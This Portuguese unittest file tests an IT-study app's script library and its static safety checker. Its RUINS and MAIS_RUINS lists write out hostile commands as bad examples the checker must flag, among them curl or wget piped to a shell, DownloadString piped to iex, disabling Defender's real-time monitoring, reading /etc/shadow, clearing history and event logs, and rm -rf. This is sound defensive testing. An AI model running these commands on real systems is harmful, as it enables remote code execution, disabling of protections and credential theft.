"""Biblioteca de scripts de TI: o conteúdo dos 36 scripts (estrutura, tom e higiene), a conferência de segurança (cada regra pega o seu exemplo ruim e nenhum script é
acusado), a sintaxe (Python com ast; PowerShell e Bash só são analisados, nunca executados, e só quando o programa existe neste computador), a trava de ensaio de cada script
que altera algo, as marcas 'Já estudei' no banco do app, a busca e os filtros, os textos copiados, a janela escondida e a função no celular. Tudo local: pasta temporária,
sem internet e sem IA; nenhum script é executado e nenhuma janela aparece na tela."""
import ast
import base64
import inspect
import os
import re
import shutil
import subprocess
import tkinter
import unittest
from unittest import mock

import customtkinter as ctk
from apoio import AmbienteDeTeste

import faxina
import modules.biblioteca_scripts as bs
import modules.biblioteca_scripts_gui as bs_gui
import modules.candidaturas as cand_db
import modules.celular_biblioteca_scripts as celular_bs
import modules.celular_menu as celular_menu
import modules.celular_telas as celular
from modules.utils import remover_acentos

PASTA_DOS_MODULOS = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "modules")
RAIZ = os.path.dirname(PASTA_DOS_MODULOS)
MEUS_MODULOS = ("biblioteca_scripts", "biblioteca_scripts_gui", "celular_biblioteca_scripts")
MEUS_ARQUIVOS = [os.path.join("modules", nome + ".py") for nome in MEUS_MODULOS] + [os.path.join("tests", "test_biblioteca_scripts.py")]
ARROBA, BARRA = chr(64), chr(92)  # Escritos assim para este arquivo não ter o sinal nem o caminho que a faxina de privacidade procura
AVISO_NA_TELA = ("Scripts escritos de memória e conferidos só quanto à sintaxe. Teste num computador de laboratório antes de usar em máquina de verdade. "
                 "Este app nunca executa nenhum script.")
MUTADORES = {"rename", "unlink", "rmdir", "mkdir", "touch", "write_text", "write_bytes", "move", "copy", "copy2", "copyfile", "copytree", "rmtree", "remove", "makedirs",
             "symlink_to", "chmod", "write", "writerow", "writerows"}

# Um exemplo ruim para cada regra de conferir_script: (linguagem, código). O teste exige uma entrada por regra, nem mais nem menos.
RUINS = {
    "arroba": ("Bash", "echo x" + ARROBA + "y"),
    "ip": ("Bash", "ping " + ".".join(("10", "0", "0", "1"))),
    "caminho_pessoal": ("PowerShell", "Get-ChildItem C:" + BARRA + "Users" + BARRA + "ana"),
    "numero_longo": ("Python", "x = " + "1" * 10),
    "baixar": ("PowerShell", "Invoke-WebRequest -Uri endereco-de-teste -OutFile a.txt"),
    "baixar_e_executar": ("Bash", "curl endereco-de-teste | bash"),
    "ofuscacao": ("Python", "import base64\nbase64.b64decode('QQ==')"),
    "comando_codificado_ps": ("PowerShell", "powershell -EncodedCommand AAAA"),
    "executa_texto_ps": ("PowerShell", "iex $texto"),
    "executa_texto_sh": ("Bash", 'eval "$comando"'),
    "executa_texto_py": ("Python", "exec(codigo)"),
    "executa_programa_ps": ("PowerShell", "Start-Process notepad"),
    "executa_programa_py": ("Python", "import os\nos.system('dir')"),
    "shell_true": ("Python", "subprocess.run('dir', shell=True)"),
    "politica_de_execucao": ("PowerShell", "Set-ExecutionPolicy Unrestricted"),
    "disable_ps": ("PowerShell", "Disable-NetAdapter -Name x"),
    "desliga_protecao": ("PowerShell", "Set-MpPreference -DisableRealtimeMonitoring $true"),
    "apaga_registros": ("Bash", "history -c"),
    "credencial": ("PowerShell", "Get-Credential"),
    "senha_no_codigo": ("Python", "senha = 'abc'"),
    "varredura": ("Bash", "nmap -p 1-100 maquina-de-teste"),
    "enviar_para_fora": ("Python", "import smtplib"),
    "persistencia": ("PowerShell", "Register-ScheduledTask -TaskName x"),
    "muda_sistema_ps": ("PowerShell", "Restart-Service spooler"),
    "muda_contas_ps": ("PowerShell", "Set-ADUser ana"),
    "muda_sistema_sh": ("Bash", "chmod 777 arquivo"),
    "remove_recurse_ps": ("PowerShell", "Remove-Item x -Recurse -WhatIf"),
    "rm_recursivo": ("Bash", "rm -rf pasta"),
    "find_muda": ("Bash", "find . -name x -delete"),
    "rmtree": ("Python", "shutil.rmtree(pasta)"),
    "robocopy_apaga": ("PowerShell", "robocopy a b /MIR"),
    "apaga_sem_whatif_ps": ("PowerShell", "Remove-Item x"),
    "escreve_sem_whatif_ps": ("PowerShell", "Set-Content -Path x -Value y"),
    "sem_trava": ("Bash", 'mkdir -p "$1"'),
}
# Os exemplos do pedido e outras formas das mesmas coisas: cada um tem que ser acusado por alguma regra
MAIS_RUINS = [
    ("PowerShell", "Invoke-Expression $x"), ("PowerShell", "iex $x"), ("PowerShell", "(New-Object Net.WebClient).DownloadString(endereco-de-teste) | iex"),
    ("PowerShell", "Invoke-WebRequest endereco-de-teste | iex"), ("Bash", "curl endereco-de-teste | bash"), ("Bash", "wget -O - endereco-de-teste | sh"),
    ("PowerShell", "powershell -enc AAAA"), ("PowerShell", "Set-ExecutionPolicy Bypass"), ("PowerShell", "Disable-WindowsOptionalFeature -Online -FeatureName x"),
    ("PowerShell", "Set-MpPreference -DisableRealtimeMonitoring 1"), ("Bash", "rm -rf /tmp/x"), ("Bash", "rm -r pasta"), ("Bash", "rm --recursive pasta"), ("Bash", "eval $x"),
    ("Bash", "exec bash"), ("Bash", "bash -c 'ls'"), ("Python", "exec(x)"), ("Python", "eval(x)"), ("Python", "compile(x, 'a', 'exec')"), ("Python", "os.system('x')"),
    ("Python", "os.popen('x')"), ("Python", "import subprocess"), ("Python", "subprocess.run(x, shell=True)"), ("Python", "shutil.rmtree(x)"),
    ("PowerShell", "Remove-Item x -Recurse -Force"), ("PowerShell", "Remove-Item x -Force"), ("PowerShell", "Out-File a.txt"), ("PowerShell", "Export-Csv -Path a.csv"),
    ("PowerShell", "param([switch]$Apagar)\nRemove-Item x"), ("PowerShell", "Stop-Process -Name x"), ("PowerShell", "net user ana"), ("Bash", "rm x"), ("Bash", "mv a b"),
    ("Bash", "tar -czf a.tar.gz pasta"), ("Bash", "dd if=a of=b"), ("Bash", "kill -9 1"), ("Bash", "systemctl restart x"), ("Bash", "apt install x"),
    ("Bash", "find . -exec rm {} +"), ("Bash", "ls | xargs rm"), ("Bash", "echo x > /var/log/messages"), ("Bash", "scp a b"),
    ("Python", "import os\nos.remove(x)"), ("Python", "from pathlib import Path\nPath(x).unlink()"), ("Python", "open(x, 'w')"), ("Python", "open(x, mode='a')"),
    ("Python", "import zipfile\nzipfile.ZipFile(x, 'w')"), ("Python", "import shutil\nshutil.move(a, b)"), ("Python", "requests.get(x)"), ("Python", "s.sendall(b'x')"),
    ("Bash", "crontab -l"), ("PowerShell", "schtasks /create"), ("Bash", "setenforce 0"), ("PowerShell", "Clear-EventLog -LogName x"),
    ("Bash", "echo 'senha=abc'"), ("Python", "token = 'abc'"), ("Bash", "cat /etc/shadow"), ("Bash", "seq 1 254"), ("PowerShell", "1..254 | ForEach-Object { x }"),
]
# O que NÃO pode ser acusado: usos comuns e inofensivos, e as formas com a trava de ensaio ligada
BONS = [
    ("PowerShell", "Get-Service | Where-Object { $_.Status -eq 'Running' } | Format-Table"), ("PowerShell", "Set-Location ."), ("PowerShell", "Get-LocalUser | Format-Table"),
    ("PowerShell", "Test-Connection -ComputerName 192.0.2.10 -Count 1 -Quiet"), ("PowerShell", "param([switch]$Apagar)\nRemove-Item x -WhatIf:(-not $Apagar)"),
    ("PowerShell", "param([switch]$Salvar)\nExport-Csv -Path a.csv -NoClobber"), ("PowerShell", "param([switch]$Executar)\nrobocopy a b /E /L"),
    ("Bash", "df -h | sort -rh | head -n 5"), ("Bash", "find . -type f -exec du -h {} +"), ("Bash", "getent passwd | awk -F: '{ print $1 }'"),
    ("Bash", 'EXECUTAR="nao"\nif [ "$EXECUTAR" = "sim" ]; then\n    mkdir -p x\nfi'), ("Bash", 'APAGAR="nao"\nif [ "$APAGAR" = "sim" ]; then\n    rm -- "$f"\nfi'),
    ("Bash", "ping -c 1 203.0.113.7"), ("Python", "import re\nr = re.compile('a')"), ("Python", "import socket\nsocket.create_connection(('localhost', 22), timeout=2)"),
    ("Python", "with open(nome, encoding='utf-8') as f:\n    f.read()"), ("Python", "open(nome, 'r')"), ("Python", "print('oi')"),
    ("Python", "APLICAR = False\nif APLICAR:\n    os.remove(x)"),
]


def fonte(nome):
    with open(os.path.join(PASTA_DOS_MODULOS, nome + ".py"), encoding="utf-8") as arquivo:
        return arquivo.read()


def frases(texto):
    return len(re.findall(r"[.!?](?:\s|$)", texto))


def pais_da_arvore(arvore):
    return {filho: pai for pai in ast.walk(arvore) for filho in ast.iter_child_nodes(pai)}


def chamadas_que_mudam_algo(arvore):
    """As chamadas de um script Python que gravam, movem, apagam ou criam alguma coisa (nomes de método e modos de abertura de arquivo)."""
    achadas = []
    for no in ast.walk(arvore):
        if not isinstance(no, ast.Call):
            continue
        f = no.func
        nome = f.attr if isinstance(f, ast.Attribute) else f.id if isinstance(f, ast.Name) else ""
        if nome in MUTADORES:
            achadas.append(no)
        elif nome in ("open", "ZipFile"):
            posicao = 0 if isinstance(f, ast.Attribute) and nome == "open" else 1
            modo = no.args[posicao].value if len(no.args) > posicao and isinstance(no.args[posicao], ast.Constant) else None
            for palavra in no.keywords:
                if palavra.arg == "mode" and isinstance(palavra.value, ast.Constant):
                    modo = palavra.value.value
            if isinstance(modo, str) and set(modo) & set("wax+"):
                achadas.append(no)
    return achadas


def dentro_do_se_aplicar(no, pais):
    filho = no
    while filho in pais:
        pai = pais[filho]
        if isinstance(pai, ast.If) and any(filho is x for x in pai.body) and any(isinstance(n, ast.Name) and n.id == "APLICAR" for n in ast.walk(pai.test)):
            return True
        filho = pai
    return False


COMANDO_DO_POWERSHELL = (  # Só ANALISA o texto (Parser.ParseInput): nunca executa nenhum script. Sem aspas duplas, para chegar inteiro ao PowerShell.
    "$ErrorActionPreference = 'Stop'; foreach ($linha in $input) { $partes = $linha.Split(':'); "
    "$texto = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($partes[1])); $tokens = $null; $erros = $null; "
    "[void][System.Management.Automation.Language.Parser]::ParseInput($texto, [ref]$tokens, [ref]$erros); "
    "foreach ($e in $erros) { 'ERRO ' + $partes[0] + ' linha ' + $e.Extent.StartLineNumber + ': ' + $e.Message }; 'FEITO ' + $partes[0] + ' ' + $erros.Count }")


def bash_de_verdade():
    """O caminho de um GNU bash (e não do atalho do WSL), ou None."""
    caminho = shutil.which("bash")
    if not caminho:
        return None
    try:
        resposta = subprocess.run([caminho, "--version"], capture_output=True, timeout=60)
    except (OSError, subprocess.TimeoutExpired):
        return None
    return caminho if b"GNU bash" in resposta.stdout else None


class SemBanco(unittest.TestCase):
    """Base dos testes que não podem tocar no banco do app: se algum tocar, falha na hora (e nenhum arquivo de banco nasce na pasta dos testes)."""
    def setUp(self):
        patch = mock.patch.object(cand_db, "_conexao", side_effect=AssertionError("abriu o banco do app"))
        self.addCleanup(patch.stop)
        patch.start()


class TestConteudo(SemBanco):
    def test_36_scripts_14_de_powershell_12_de_bash_e_10_de_python_com_ids_e_titulos_unicos(self):
        self.assertEqual(len(bs.SCRIPTS), 36)
        self.assertEqual(bs.contagem_por_linguagem(), {"PowerShell": 14, "Bash": 12, "Python": 10})
        self.assertEqual(len({s.id for s in bs.SCRIPTS}), 36)
        self.assertEqual(len({s.titulo for s in bs.SCRIPTS}), 36)
        prefixos = {"PowerShell": "ps_", "Bash": "sh_", "Python": "py_"}
        for s in bs.SCRIPTS:
            self.assertRegex(s.id, r"^[a-z0-9_]+$")
            self.assertTrue(s.id.startswith(prefixos[s.linguagem]), s.id)
            self.assertIs(bs.script(s.id), s)

    def test_todos_os_campos_estao_preenchidos_e_no_formato_pedido(self):
        for s in bs.SCRIPTS:
            self.assertIn(s.linguagem, bs.LINGUAGENS, s.id)
            self.assertIn(s.nivel, (1, 2), s.id)
            self.assertIn(s.categoria, bs.CATEGORIAS, s.id)
            self.assertIn(s.modo, bs.MODOS, s.id)
            for campo in ("titulo", "serve", "quando", "pergunta", "explicacao"):
                valor = getattr(s, campo)
                self.assertIsInstance(valor, str, (s.id, campo))
                self.assertEqual(valor, valor.strip(), (s.id, campo))
                self.assertGreaterEqual(len(valor), 20, (s.id, campo))
                self.assertIsNone(re.search(r"[\x00-\x1f\x7f]", valor), (s.id, campo))  # Nada de tabulação nem quebra de linha escondida (\t em texto comum vira TAB)
            self.assertGreaterEqual(frases(s.serve), 1, s.id)
            self.assertLessEqual(frases(s.serve), 2, s.id)  # "Para que serve": uma ou duas frases
            self.assertLessEqual(frases(s.explicacao), 3, s.id)  # "Como explicar na entrevista": até 3 frases
            self.assertTrue(s.pergunta.endswith("?"), s.id)
            self.assertTrue(3 <= len(s.funciona) <= 6, s.id)
            self.assertTrue(1 <= len(s.testar) <= 6, s.id)
            self.assertTrue(1 <= len(s.cuidados) <= 6, s.id)
            for item in (*s.funciona, *s.testar, *s.cuidados):
                self.assertIsInstance(item, str)
                self.assertGreaterEqual(len(item), 20, (s.id, item))
                self.assertEqual(item, item.strip(), (s.id, item))
                self.assertIsNone(re.search(r"[\x00-\x1f\x7f]", item), (s.id, item))

    def test_cada_categoria_tem_pelo_menos_3_scripts_e_os_dois_niveis_existem(self):
        for categoria in bs.CATEGORIAS:
            self.assertGreaterEqual(sum(s.categoria == categoria for s in bs.SCRIPTS), 3, categoria)
        self.assertEqual({s.nivel for s in bs.SCRIPTS}, {1, 2})
        self.assertEqual(set(bs.NIVEIS), {1, 2})
        self.assertEqual(len(bs.CATEGORIAS), 7)

    def test_o_codigo_tem_ate_40_linhas_linhas_curtas_comentarios_e_cabe_numa_tela_do_celular(self):
        for s in bs.SCRIPTS:
            linhas = s.codigo.split("\n")
            self.assertLessEqual(len(linhas), 40, s.id)
            self.assertTrue(all(len(linha) <= 120 for linha in linhas), s.id)
            self.assertGreaterEqual(len([l for l in linhas if "#" in l and not l.startswith("#!")]), 2, s.id)  # Comentários curtos explicando
            self.assertTrue(next(l for l in linhas if not l.startswith("#!")).startswith("#"), s.id)  # A primeira linha diz o que o script faz
            self.assertLess(len(s.codigo), celular.MAX_TEXTO, s.id)
            self.assertNotIn("\t", s.codigo, s.id)
            self.assertNotIn("\r", s.codigo, s.id)
            self.assertEqual(s.codigo, s.codigo.strip("\n"), s.id)

    def test_powershell_so_tem_acento_nos_comentarios(self):
        for s in (x for x in bs.SCRIPTS if x.linguagem == bs.POWERSHELL):
            for linha in s.codigo.splitlines():
                achou = re.search(r"[^\x00-\x7f]", linha)  # O Windows PowerShell mais antigo lê arquivo sem BOM como ANSI e embaralha o acento dos textos
                if achou:
                    self.assertIn("#", linha[:achou.start()], f"{s.id}: {linha}")

    def test_o_ensaio_e_o_padrao_e_so_quem_nao_altera_nada_e_leitura(self):
        for s in bs.SCRIPTS:
            altera = bs.altera_algo(s.codigo, s.linguagem)
            if s.modo == bs.MODO_LEITURA:
                self.assertFalse(altera, s.id)
            else:
                self.assertTrue(altera, s.id)
                self.assertTrue(bs.tem_trava(s.codigo, s.linguagem), s.id)
        self.assertEqual(sorted(s.id for s in bs.SCRIPTS if s.modo == bs.MODO_ENSAIO),
                         ["ps_backup_robocopy", "ps_inventario_csv", "ps_limpar_antigos", "py_backup_zip", "py_juntar_csv", "py_quarentena_antigos", "py_renomear_lote",
                          "sh_backup_tar", "sh_limpar_antigos"])

    def test_nenhum_texto_traz_preco_multa_ou_ano(self):
        for s in bs.SCRIPTS:
            for texto in (s.titulo, s.serve, s.quando, s.codigo, *s.funciona, *s.testar, *s.cuidados, s.pergunta, s.explicacao):
                self.assertIsNone(re.search(r"R\$|US\$|€|\bmulta\b|\bpreço|\b20[1-3]\d\b", texto), (s.id, texto[:60]))  # Nada de ano (o 2000 de um -MaxEvents não é ano)

    def test_a_tela_leva_o_aviso_do_pedido_ao_pe_da_letra_e_diz_que_cola_de_comandos_e_praticar_sql_existem(self):
        self.assertEqual(bs.AVISO, AVISO_NA_TELA)
        self.assertIn("Cola de comandos de TI", bs.OUTRAS_FUNCOES)
        self.assertIn("Praticar SQL", bs.OUTRAS_FUNCOES)
        self.assertIn("nunca executa", bs.introducao())
        self.assertIn("36", bs.introducao())
        self.assertIn("sem acento de propósito", bs.LIMITES)
        self.assertIn("documentação oficial", bs.LIMITES)  # Os nomes mudam com a versão: o aluno é mandado para a fonte


class TestConferencia(SemBanco):
    def test_nenhum_dos_36_scripts_e_acusado(self):
        for s in bs.SCRIPTS:
            self.assertEqual(bs.conferir_script(s.codigo, s.linguagem), [], s.id)
            self.assertTrue(bs.linha_da_conferencia(s).startswith("✔"), s.id)

    def test_as_regras_sao_bem_formadas_e_cada_uma_tem_o_seu_exemplo_ruim(self):
        ids = [r.id for r in bs.REGRAS]
        self.assertEqual(len(ids), len(set(ids)))
        self.assertEqual(set(RUINS), set(ids))  # Regra nova sem exemplo (ou exemplo de regra que sumiu) falha aqui
        self.assertEqual(len({r.motivo for r in bs.REGRAS}), len(ids))
        for regra in bs.REGRAS:
            self.assertTrue(regra.motivo and regra.linguagens and set(regra.linguagens) <= set(bs.LINGUAGENS), regra.id)
            linguagem, codigo = RUINS[regra.id]
            self.assertIn(linguagem, regra.linguagens, regra.id)
            self.assertIn(regra.motivo, bs.conferir_script(codigo, linguagem), regra.id)

    def test_os_exemplos_do_pedido_e_outras_formas_das_mesmas_coisas_sao_todos_acusados(self):
        for linguagem, codigo in MAIS_RUINS:
            self.assertNotEqual(bs.conferir_script(codigo, linguagem), [], (linguagem, codigo))
            self.assertTrue(bs.linha_da_conferencia(bs.Script("x", "x", linguagem, 1, bs.CATEGORIAS[0], bs.MODO_LEITURA, "", "", codigo, (), (), (), "", "")).startswith("⚠"))

    def test_usos_comuns_e_as_formas_com_a_trava_ligada_nao_sao_acusados(self):
        for linguagem, codigo in BONS:
            self.assertEqual(bs.conferir_script(codigo, linguagem), [], (linguagem, codigo))

    def test_apagar_so_passa_com_a_trava_de_ensaio(self):
        sem = 'rm -- "$f"'
        com = 'APAGAR="nao"\nif [ "$APAGAR" = "sim" ]; then\n    rm -- "$f"\nfi'
        self.assertIn(next(r.motivo for r in bs.REGRAS if r.id == "sem_trava"), bs.conferir_script(sem, "Bash"))
        self.assertEqual(bs.conferir_script(com, "Bash"), [])
        sem = "Remove-Item $x"
        com = "param([switch]$Apagar)\nRemove-Item $x -WhatIf:(-not $Apagar)"
        self.assertNotEqual(bs.conferir_script(sem, "PowerShell"), [])
        self.assertEqual(bs.conferir_script(com, "PowerShell"), [])
        self.assertNotEqual(bs.conferir_script("Remove-Item $x -Recurse -Force", "PowerShell"), [])
        self.assertNotEqual(bs.conferir_script("param([switch]$Apagar)\nRemove-Item $x -Recurse -WhatIf:(-not $Apagar)", "PowerShell"), [])  # Recurse nunca passa
        self.assertNotEqual(bs.conferir_script("import shutil\nAPLICAR = False\nif APLICAR:\n    shutil.rmtree(x)", "Python"), [])  # rmtree nunca passa

    def test_enderecos_de_exemplo_passam_e_os_outros_nao(self):
        for ip in ("192.0.2.1", "198.51.100.200", "203.0.113.7"):
            self.assertEqual(bs.conferir_script("ping " + ip, "Bash"), [], ip)
        # Os que NÃO são de exemplo são montados por partes: este arquivo, como os outros, não pode ter nenhum endereço fora dos reservados
        for partes in (("192", "0", "3", "1"), ("198", "51", "101", "1"), ("203", "0", "114", "7"), ("10", "0", "0", "1"), ("8", "8", "8", "8")):
            ip = ".".join(partes)
            self.assertNotEqual(bs.conferir_script("ping " + ip, "Bash"), [], ip)

    def test_linguagem_desconhecida_e_codigo_que_nao_e_texto_dao_erro_comum(self):
        for linguagem in ("Perl", "", None, "bash", 5):
            with self.assertRaises(ValueError, msg=linguagem):
                bs.conferir_script("echo oi", linguagem)
        for codigo in (None, 5, b"echo oi", ["echo"]):
            with self.assertRaises(ValueError, msg=codigo):
                bs.conferir_script(codigo, "Bash")
        self.assertEqual(bs.conferir_script("", "Bash"), [])

    def test_a_conferencia_nunca_executa_nada_e_e_sempre_a_mesma(self):
        s = bs.script("sh_limpar_antigos")
        self.assertEqual(bs.conferir_script(s.codigo, s.linguagem), bs.conferir_script(s.codigo, s.linguagem))
        self.assertIn("Isso não prova que o script é seguro", bs.linha_da_conferencia(s))


class TestSintaxe(SemBanco):
    def test_python_passa_pelo_ast(self):
        for s in (x for x in bs.SCRIPTS if x.linguagem == bs.PYTHON):
            ast.parse(s.codigo, filename=s.id)

    def test_python_so_mexe_em_algo_dentro_do_se_aplicar_e_a_constante_comeca_falsa(self):
        for s in (x for x in bs.SCRIPTS if x.linguagem == bs.PYTHON):
            arvore = ast.parse(s.codigo)
            mudam = chamadas_que_mudam_algo(arvore)
            if s.modo == bs.MODO_LEITURA:
                self.assertEqual(mudam, [], s.id)
                continue
            self.assertTrue(mudam, s.id)
            pais = pais_da_arvore(arvore)
            for chamada in mudam:
                self.assertTrue(dentro_do_se_aplicar(chamada, pais), f"{s.id}: linha {chamada.lineno}")
            trava = [n for n in arvore.body if isinstance(n, ast.Assign) and [t.id for t in n.targets if isinstance(t, ast.Name)] == ["APLICAR"]]
            self.assertEqual(len(trava), 1, s.id)
            self.assertIs(trava[0].value.value, False, s.id)

    def test_python_nao_apaga_pasta_inteira_nem_chama_outro_programa(self):
        for s in (x for x in bs.SCRIPTS if x.linguagem == bs.PYTHON):
            nomes = {n.id for n in ast.walk(ast.parse(s.codigo)) if isinstance(n, ast.Name)} | {n.attr for n in ast.walk(ast.parse(s.codigo)) if isinstance(n, ast.Attribute)}
            self.assertEqual(nomes & {"rmtree", "system", "popen", "Popen", "run", "call", "eval", "exec", "__import__", "remove", "unlink", "rmdir"}, set(), s.id)

    def test_bash_so_muda_algo_dentro_do_se_da_trava(self):
        for s in (x for x in bs.SCRIPTS if x.linguagem == bs.BASH):
            linhas = s.codigo.split("\n")
            mudam = [i for i, l in enumerate(linhas) if not l.strip().startswith(("#", "echo")) and bs.altera_algo(l.split(" #")[0], bs.BASH)]
            if s.modo == bs.MODO_LEITURA:
                self.assertEqual(mudam, [], s.id)
                continue
            self.assertTrue(mudam, s.id)
            se = next(i for i, l in enumerate(linhas) if re.search(r'^\s*if \[ "\$(?:APAGAR|EXECUTAR)" = "sim" \]; then$', l))
            recuo = len(linhas[se]) - len(linhas[se].lstrip())
            fim = next(i for i in range(se + 1, len(linhas)) if linhas[i].strip() in ("else", "fi") and len(linhas[i]) - len(linhas[i].lstrip()) == recuo)
            for i in mudam:
                self.assertTrue(se < i < fim, f"{s.id}: linha {i + 1} fora do se da trava")
            self.assertTrue(re.search(r'^(?:APAGAR|EXECUTAR)="nao"', s.codigo, re.M), s.id)

    def test_powershell_so_grava_ou_apaga_com_a_trava_de_ensaio(self):
        limpar = bs.script("ps_limpar_antigos").codigo
        self.assertEqual([l for l in limpar.split("\n") if re.search(r"\bRemove-Item\b", l) and not l.lstrip().startswith("#")],
                         ["if ($arquivos) { $arquivos | Remove-Item -WhatIf:(-not $Apagar) }"])
        self.assertNotRegex(limpar, r"Remove-Item[^\n]*(?:-Force|-Recurse)")  # O comando de apagar nunca força nem apaga pasta inteira
        self.assertRegex(limpar, r"\[switch\]\$Apagar\s")
        inventario = bs.script("ps_inventario_csv").codigo.split("\n")
        se = inventario.index("if ($Salvar) {")
        senao = inventario.index("} else {")
        gravam = [i for i, l in enumerate(inventario) if "Export-Csv" in l and not l.lstrip().startswith("#")]
        self.assertEqual(len(gravam), 1)
        self.assertTrue(se < gravam[0] < senao)
        self.assertIn("-NoClobber", inventario[gravam[0]])  # Nunca sobrescreve um relatório que já existe
        copia = bs.script("ps_backup_robocopy").codigo.split("\n")
        se, senao = copia.index("if ($Executar) {"), copia.index("} else {")
        chamadas = [i for i, l in enumerate(copia) if l.strip().startswith("robocopy ")]
        self.assertEqual(len(chamadas), 2)
        self.assertTrue(se < chamadas[0] < senao and "/L" not in copia[chamadas[0]].split())
        self.assertTrue(chamadas[1] > senao and "/L" in copia[chamadas[1]].split())  # O ramo do ensaio só lista

    def test_powershell_passa_pelo_analisador_sem_executar_nada(self):
        programa = shutil.which("powershell.exe") or shutil.which("powershell")
        if not programa:
            self.skipTest("o PowerShell não está neste computador")
        entradas = [(s.id, s.codigo) for s in bs.SCRIPTS if s.linguagem == bs.POWERSHELL]
        entradas += [("controle_quebrado", 'if ($x -eq 1) { "falta fechar"\n'), ("controle_certo", '$x = 1\nif ($x -eq 1) { "ok" }\n')]
        texto = "\n".join(f"{nome}:{base64.b64encode(codigo.encode('utf-8')).decode('ascii')}" for nome, codigo in entradas) + "\n"
        try:
            resposta = subprocess.run([programa, "-NoProfile", "-NonInteractive", "-Command", COMANDO_DO_POWERSHELL], input=texto.encode("ascii"), capture_output=True, timeout=300)
        except subprocess.TimeoutExpired:
            self.skipTest("o PowerShell demorou demais para responder (o computador está ocupado)")
        saida = resposta.stdout.decode("utf-8", "replace")
        erros = {nome: int(n) for nome, n in re.findall(r"^FEITO (\S+) (\d+)\s*$", saida, re.M)}
        self.assertEqual(set(erros), {nome for nome, _ in entradas}, saida[:600])  # Todos foram analisados (o PowerShell não parou no meio)
        self.assertGreaterEqual(erros["controle_quebrado"], 1)  # O analisador acha o erro de propósito: o teste não passa por distração
        self.assertEqual(erros["controle_certo"], 0)
        for s in (x for x in bs.SCRIPTS if x.linguagem == bs.POWERSHELL):
            self.assertEqual(erros[s.id], 0, f"{s.id}: {saida[:900]}")

    def test_bash_passa_pelo_bash_n_sem_executar_nada(self):
        programa = bash_de_verdade()
        if not programa:
            self.skipTest("o bash (GNU) não está neste computador")
        try:
            for s in (x for x in bs.SCRIPTS if x.linguagem == bs.BASH):
                resposta = subprocess.run([programa, "-n"], input=s.codigo.encode("utf-8"), capture_output=True, timeout=60)  # -n lê e confere, sem executar
                self.assertEqual((resposta.returncode, resposta.stderr.decode("utf-8", "replace")), (0, ""), s.id)
            quebrado = subprocess.run([programa, "-n"], input=b'if [ -z "$x" ]; then\n  echo oi\n', capture_output=True, timeout=60)
        except subprocess.TimeoutExpired:
            self.skipTest("o bash demorou demais para responder (o computador está ocupado)")
        self.assertNotEqual(quebrado.returncode, 0)  # O controle: um script quebrado de propósito tem que ser recusado


class TestArquitetura(SemBanco):
    def arvore(self, nome):
        return ast.parse(fonte(nome))

    def imports(self, nome):
        nomes = set()
        for no in ast.walk(self.arvore(nome)):
            if isinstance(no, ast.Import):
                nomes |= {a.name for a in no.names}
            elif isinstance(no, ast.ImportFrom) and no.module:
                nomes.add(("modules." if no.level == 1 else "") + no.module)
        return nomes

    def test_a_logica_so_importa_re_collections_o_banco_e_utils_e_nunca_abre_arquivo_nem_chama_programa(self):
        logica = self.imports("biblioteca_scripts")
        self.assertEqual(logica, {"re", "collections", "modules.candidaturas", "modules.utils"})
        self.assertEqual(logica & {"subprocess", "os", "shutil", "socket", "ctypes", "pathlib", "importlib", "sys", "builtins", "tkinter", "customtkinter"}, set())
        chamadas = {n.func.id for n in ast.walk(self.arvore("biblioteca_scripts")) if isinstance(n, ast.Call) and isinstance(n.func, ast.Name)}
        self.assertEqual(chamadas & {"open", "eval", "exec", "compile", "__import__", "input", "getattr", "setattr", "globals", "locals"}, set())
        nomes_usados = {n.attr for n in ast.walk(self.arvore("biblioteca_scripts")) if isinstance(n, ast.Attribute)}
        self.assertEqual(nomes_usados & {"system", "popen", "Popen", "run", "startfile", "rmtree", "unlink", "rename", "mkdir", "write_text"}, set())

    def test_logica_e_celular_sem_janela_tela_sem_navegador_e_ninguem_com_ia(self):
        celular_ = self.imports("celular_biblioteca_scripts")
        tela = self.imports("biblioteca_scripts_gui")
        for nome in MEUS_MODULOS:
            self.assertTrue(ast.get_docstring(self.arvore(nome)), nome)
        for sem_janela in (self.imports("biblioteca_scripts"), celular_):
            self.assertEqual([i for i in sem_janela if i.split(".")[0] in ("tkinter", "customtkinter") or i.endswith("_gui")], [])
        self.assertEqual([i for i in tela if i.startswith("selenium")], [])
        self.assertEqual((self.imports("biblioteca_scripts") | celular_ | tela) & {"modules.gemini_api", "modules.claude_api", "modules.ia_cliente"}, set())
        self.assertEqual(celular_, {"modules.biblioteca_scripts", "modules.celular_telas"})
        self.assertEqual(tela, {"tkinter", "customtkinter", "modules.biblioteca_scripts", "modules.ui_tema"})

    def test_abrir_so_pede_a_janela_principal(self):
        inspect.signature(bs_gui.abrir).bind(None)  # É o que a aba Novas funções exige de toda função
        with self.assertRaises(TypeError):
            inspect.signature(bs_gui.abrir).bind(None, None)

    def test_o_titulo_nao_repete_o_emoji_de_outra_funcao_nem_de_pagina_do_menu_e_o_id_e_o_resumo_estao_no_formato(self):
        emoji = celular_bs.TITULO.split()[0]
        self.assertEqual(emoji, "📃")
        self.assertEqual(celular_bs.TITULO, bs.TITULO)
        titulos = re.findall(r'^\s*\("(\S+) [^"]+", "', fonte("novas_funcoes_gui"), re.M)
        self.assertLessEqual(titulos.count(emoji), 1)  # Zero antes de a função entrar na lista e uma (a dela) depois
        self.assertNotIn(emoji, [pagina[1].split()[0] for pagina in celular_menu.PAGINAS])  # O nome da página do menu é o segundo item
        self.assertRegex(fonte("celular_biblioteca_scripts"), r'(?m)^TITULO = "📃 ')  # Literal: os outros testes leem o emoji com expressão regular
        outros = [m for m in os.listdir(PASTA_DOS_MODULOS) if m.startswith("celular_") and m.endswith(".py") and m != "celular_biblioteca_scripts.py"]
        for nome in outros:
            achou = re.search(r'^TITULO = "(\S+) ', fonte(nome[:-3]), re.M)
            self.assertTrue(achou is None or achou.group(1) != emoji, nome)  # Nenhum outro adaptador do celular usa o mesmo emoji
            achou = re.search(r'^ID = "([^"]+)"', fonte(nome[:-3]), re.M)
            self.assertTrue(achou is None or achou.group(1) != celular_bs.ID, nome)
        self.assertEqual(celular_bs.ID, "biblioteca_scripts")
        self.assertRegex(celular_bs.ID, r"^[a-z0-9_]+$")
        self.assertGreaterEqual(len(celular_bs.RESUMO), 25)
        self.assertTrue(celular_bs.RESUMO.endswith("."))
        self.assertNotIn("Novo na", celular_bs.RESUMO + celular_bs.TITULO)
